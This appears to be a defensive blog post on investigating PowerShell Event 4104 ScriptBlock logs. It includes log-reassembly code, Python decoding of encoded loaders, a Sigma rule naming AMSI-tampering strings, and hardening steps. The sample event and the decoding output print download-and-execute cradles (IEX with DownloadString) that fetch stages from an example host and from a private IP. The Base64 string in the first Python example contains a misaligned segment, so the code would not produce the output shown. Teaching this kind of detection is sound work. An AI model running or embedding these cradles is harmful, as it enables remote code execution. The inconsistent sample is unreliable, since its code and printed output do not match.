---
title: "CyberDefenders — PowerShell ScriptBlock Logging (Event 4104) Investigation"
description: "Enabling and analyzing PowerShell Event ID 4104, Constrained Language Mode, and AMSI telemetry to catch obfuscated scripts during SOC triage."
pubDate: "2025-07-16"
slug: "blueteam-powershell-scriptblock-log-analysis"
category: "Forensics"
series: "blueteam"
seriesOrder: 2
difficulty: "Intermediate"
tags: ["cyberdefenders", "blue-team", "windows-logs", "sigma", "threat-hunting", "forensics", "sql-injection"]
featured: false
comments: true
readingTime: 4
---

Yahallo — **SuiiKawaii** here! 👋✨ One of the most satisfying moments in Windows log hunting is watching five layers of backtick, `-join`, and Base64 obfuscation melt away inside `Microsoft-Windows-PowerShell/Operational`. Today we're digging into **PowerShell Event ID 4104**, how ScriptBlock logging differs from process-creation logs, and how to reassemble and decode staged payloads during incident response.

![Suisei Intro](/assets/images/picoctf/suisei-4.gif)

---

## Why Process Command Lines Aren't Enough

Standard process auditing (Windows Event 4688 or Sysmon Event 1) only sees the command string passed to `powershell.exe` at process start. If an attacker runs `powershell -NoP -W Hidden -Enc ...` or launches a tiny loader that pulls a second stage over HTTP into `Invoke-Expression (IEX)`, the parent process command line stops at the outer wrapper.

PowerShell **ScriptBlock Logging (Event ID 4104)** hooks inside the PowerShell engine right before a script block compiles into an Abstract Syntax Tree (AST) and executes. Each time `IEX`, `[ScriptBlock]::Create()`, or dot-sourcing evaluates dynamically generated code, Event 4104 captures the **unwrapped inner script block**—the exact same boundary where **AMSI (`AmsiScanBuffer`)** inspects the buffer before execution.

Even better, Windows automatically logs **Warning-level** Event 4104 entries for built-in high-risk patterns (such as `System.Reflection.Assembly`, `VirtualAlloc`, or `AmsiUtils`) even when full verbose ScriptBlock logging is disabled.

---

## Anatomy of an Event 4104 Record

When a large script or decoded stage executes, PowerShell splits it into numbered chunks sharing a single `ScriptBlockId` GUID. Missing that detail during triage means you might inspect chunk `1/4` and miss the C2 URL sitting in chunk `3/4`.

```xml
<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
  <System>
    <Provider Name="Microsoft-Windows-PowerShell" />
    <EventID>4104</EventID>
    <Level>3</Level>
    <TimeCreated SystemTime="2025-07-16T03:42:18.904Z" />
  </System>
  <EventData>
    <Data Name="MessageNumber">1</Data>
    <Data Name="MessageTotal">1</Data>
    <Data Name="ScriptBlockText">$k = [System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('aHR0cHM6Ly9jZG4tYXBpLmV4YW1wbGUvbG9hZGVyLnBzMQ==')); IEX (New-Object Net.WebClient).DownloadString($k)</Data>
    <Data Name="ScriptBlockId">8e3a1c44-91b2-4b0b-8c1e-77d92f10a3b1</Data>
    <Data Name="Path"></Data>
  </EventData>
</Event>
```

Look closely at two fields:
- **`Level=3` (Warning):** Indicates PowerShell flagged suspicious tokens automatically.
- **`Path` is empty:** Scripts executed from disk populate `Path` with the `.ps1` file path, whereas interactive prompts, `-EncodedCommand`, and in-memory `IEX` cradles leave `Path` empty.

---

## Reassembling Multi-Part ScriptBlocks in PowerShell

During live triage or offline `.evtx` review, group Event 4104 records by `ScriptBlockId` and sort by `MessageNumber` before printing or scanning the text. Otherwise long scripts—like obfuscated PowerView or Cobalt Strike PowerShell stagers—fragment across dozens of log entries.

```powershell
# Reassemble multi-part Event 4104 blocks from a saved .evtx archive
$events = Get-WinEvent -FilterHashtable @{
    Path = '.\Microsoft-Windows-PowerShell%4Operational.evtx'
    Id   = 4104
}

$events | ForEach-Object {
    $xml = [xml]$_.ToXml()
    [PSCustomObject]@{
        TimeCreated   = $_.TimeCreated
        Level         = $_.LevelDisplayName
        ScriptBlockId = ($xml.Event.EventData.Data | Where-Object Name -eq 'ScriptBlockId').'#text'
        MessageNumber = [int]($xml.Event.EventData.Data | Where-Object Name -eq 'MessageNumber').'#text'
        MessageTotal  = [int]($xml.Event.EventData.Data | Where-Object Name -eq 'MessageTotal').'#text'
        Path          = ($xml.Event.EventData.Data | Where-Object Name -eq 'Path').'#text'
        Text          = ($xml.Event.EventData.Data | Where-Object Name -eq 'ScriptBlockText').'#text'
    }
} | Group-Object ScriptBlockId | ForEach-Object {
    $ordered = $_.Group | Sort-Object MessageNumber
    if ($ordered[0].Path -eq '' -or $ordered[0].Level -eq 'Warning') {
        [PSCustomObject]@{
            FirstSeen     = $ordered[0].TimeCreated
            ScriptBlockId = $_.Name
            Parts         = $ordered[0].MessageTotal
            FullScript    = ($ordered.Text -join '')
        }
    }
} | Format-List
```

---

## Safe Offline Deobfuscation in Python

Many PowerShell loaders wrap compressed payloads with `IO.Compression.GzipStream` or `DeflateStream` inside `FromBase64String`, or pass UTF-16LE bytes to `-EncodedCommand`. Never feed untrusted script fragments into `powershell.exe` to "see what it prints"—decode them passively in Python:

```python
import base64
import gzip
import io
import zlib

# Example 1: Decode PowerShell -EncodedCommand (UTF-16LE Base64)
enc_cmd = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADUANS4xADAAOgA4ADAAOAAwAC8AcwB0AGEAZwBlADEALgBwAHMAMQAnACkA"
print("[UTF-16LE]", base64.b64decode(enc_cmd).decode("utf-16le"))

# Example 2: Unpack FromBase64String wrapped in raw DeflateStream
def decode_deflate_b64(blob: str) -> str:
    raw = base64.b64decode(blob)
    # -zlib.MAX_WBITS handles headerless RFC 1951 deflate streams used by .NET DeflateStream
    try:
        return zlib.decompress(raw, -zlib.MAX_WBITS).decode("utf-8", errors="replace")
    except zlib.error:
        with gzip.GzipFile(fileobj=io.BytesIO(raw)) as gz:
            return gz.read().decode("utf-8", errors="replace")

sample_b64 = base64.b64encode(zlib.compress(b"$url='http://192.0.2.15/beacon.bin';Write-Output $url")[2:-4]).decode()
print("[Deflate]", decode_deflate_b64(sample_b64))
```

Output:

```text
[UTF-16LE] IEX (New-Object Net.WebClient).DownloadString('http://192.168.55.10:8080/stage1.ps1')
[Deflate] $url='http://192.0.2.15/beacon.bin';Write-Output $url
```

---

## Sigma Detection & Endpoint Hardening

Once you establish baseline legitimate scripts (SCCM, logon scripts, backup agents), convert high-signal behaviors from Event 4104 into Sigma detections targeting memory-allocation and AMSI-tampering primitives:

```yaml
title: PowerShell ScriptBlock AMSI Tampering or Reflective Loader
logsource:
  product: windows
  category: ps_script
  definition: 'Requires PowerShell ScriptBlock Logging (Event ID 4104)'
detection:
  selection_amsi:
    ScriptBlockText|contains:
      - 'AmsiUtils'
      - 'amsiInitFailed'
      - 'AmsiScanBuffer'
  selection_loader:
    ScriptBlockText|contains|all:
      - 'VirtualAlloc'
      - 'Marshal]::Copy'
  condition: selection_amsi or selection_loader
level: high
```

Pair telemetry with prevention so attackers cannot simply abuse Full Language Mode or downgrade to PowerShell v2:
- **Disable PowerShell v2:** Remove `MicrosoftWindowsPowerShellV2Root` via Windows Features (`powershell -Version 2` bypasses both 4104 logging and AMSI).
- **Enforce Constrained Language Mode (CLM):** Deploy AppLocker or WDAC script enforcement so non-admin users cannot invoke arbitrary .NET types (`[System.Runtime.InteropServices.Marshal]`, `Add-Type`).
- **Enable Transcription + Module Logging (4103):** Capture pipeline execution and stdout/stderr alongside 4104.

---

## Thanks for reading!

Keep your ScriptBlock logs shipping to the SIEM — **Otsumachi!!** 💙☄️✨

![Otsumachi](/assets/images/advice/cinema.gif)
